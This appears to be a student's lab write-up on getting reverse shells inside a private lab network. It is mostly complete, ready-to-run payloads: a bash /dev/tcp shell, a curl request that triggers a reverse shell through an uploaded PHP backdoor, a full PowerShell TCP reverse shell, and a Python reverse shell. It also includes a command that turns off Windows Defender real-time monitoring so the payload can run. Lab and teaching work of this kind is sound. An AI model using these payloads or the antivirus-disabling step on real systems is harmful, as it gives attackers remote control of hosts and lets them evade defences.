# Lab

## Reverse Shell on linux

A reverse shell is when you trick a target machine into initiating a connection back to the attacker, rather than the attacker connecting to the target. This bypasses firewall restrictions because outbound (egress) traffic is typically allowed, while inbound (ingress) connections are often blocked

### Start nc listener on kali

`nc` (netcat) is a networking utility that can listen for incoming TCP/UDP connections on a specified port. When used as a listener (`nc -lvnp PORT`), it acts like an open "phone waiting to receive a call" — so when the target machine executes the reverse shell, it connects back to that waiting listener, giving you an interactive session.

```bash
nc -lvnp 4449
```

### Rocky 

#### SSH 

```bash
ssh connor.mccracken@cyber.local@10.0.17.200
```

cyber.local credentials

#### Run the reverse shell

```bash
bash -i >& /dev/tcp/YOUR_KALI_IP/4449 0>&1
```



* `bash -i`| Launch an interactive bash shell    
* `>& `| Redirect stdout + stderr into that TCP connection  
   * `stdout` — normal results coming out
   * `stderr` — error messages coming out
* `/dev/tcp/IP/PORT` | A bash trick — opens a TCP connection to that IP and port
* `0>&1` | Redirect stdin from that same TCP connection
   * `stdin` — keyboard/commands going in

<img width="446" height="83" alt="image" src="https://github.com/user-attachments/assets/8f0a16c7-e7e3-473f-a10c-2bddbf2b0632" />

### Wireshark Capture

#### Run a few commands using the nc listener 

```bash
id
ls 
whoami
```

#### Capture

<img width="762" height="331" alt="image" src="https://github.com/user-attachments/assets/418b423b-dad8-46aa-838f-74e64d111e82" />


## Reverse shell via Pippen Webshell

We already have simple-backdoor.php uploaded to pippen, so leveraging that we can upload a simple reverse shell to pippen then use it 


### Start your listener

```bash
nc -lvnp 4449
```

### Run the simple reverse shell

```bash
curl -G "http://10.0.5.25/upload/simple-backdoor.php" --data-urlencode "cmd=bash -i >& /dev/tcp/10.0.17.37/4449 0>&1"
```

The `-G` flag sends it as a GET request and `--data-urlencode` handles all the special characters (`>&`, `&`, spaces) automatically so you don't have to manually encode anything.

<img width="488" height="96" alt="image" src="https://github.com/user-attachments/assets/ec665f2f-414f-4449-860a-8ada701f39f3" />


## Windows Powershell Reverse Shell in cmd

### Start listener

```bash
nc -lvnp 4449
```

```bash
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.37',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

This will fail to start



### Disable Windows Defender 

```bash
Set-MpPreference -DisableRealtimeMonitoring $true
```

### Run this again now 

```bash
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.37',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

<img width="497" height="259" alt="image" src="https://github.com/user-attachments/assets/851d9a2a-fa09-495c-82c4-0a90aaaef6a3" />


## Python reverse shell

### Start listener 

```bash
nc -lvnp 4449
```

### SSH into rocky

```bash
ssh connor.mccracken@cyber.local@10.0.17.200
```

### Run this python reverse shell

```bash
python3 -c 'import
socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.37",4449));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"])'
```

<img width="1113" height="232" alt="image" src="https://github.com/user-attachments/assets/1b0f30e3-55f7-42bb-abaf-f225d7a91438" />
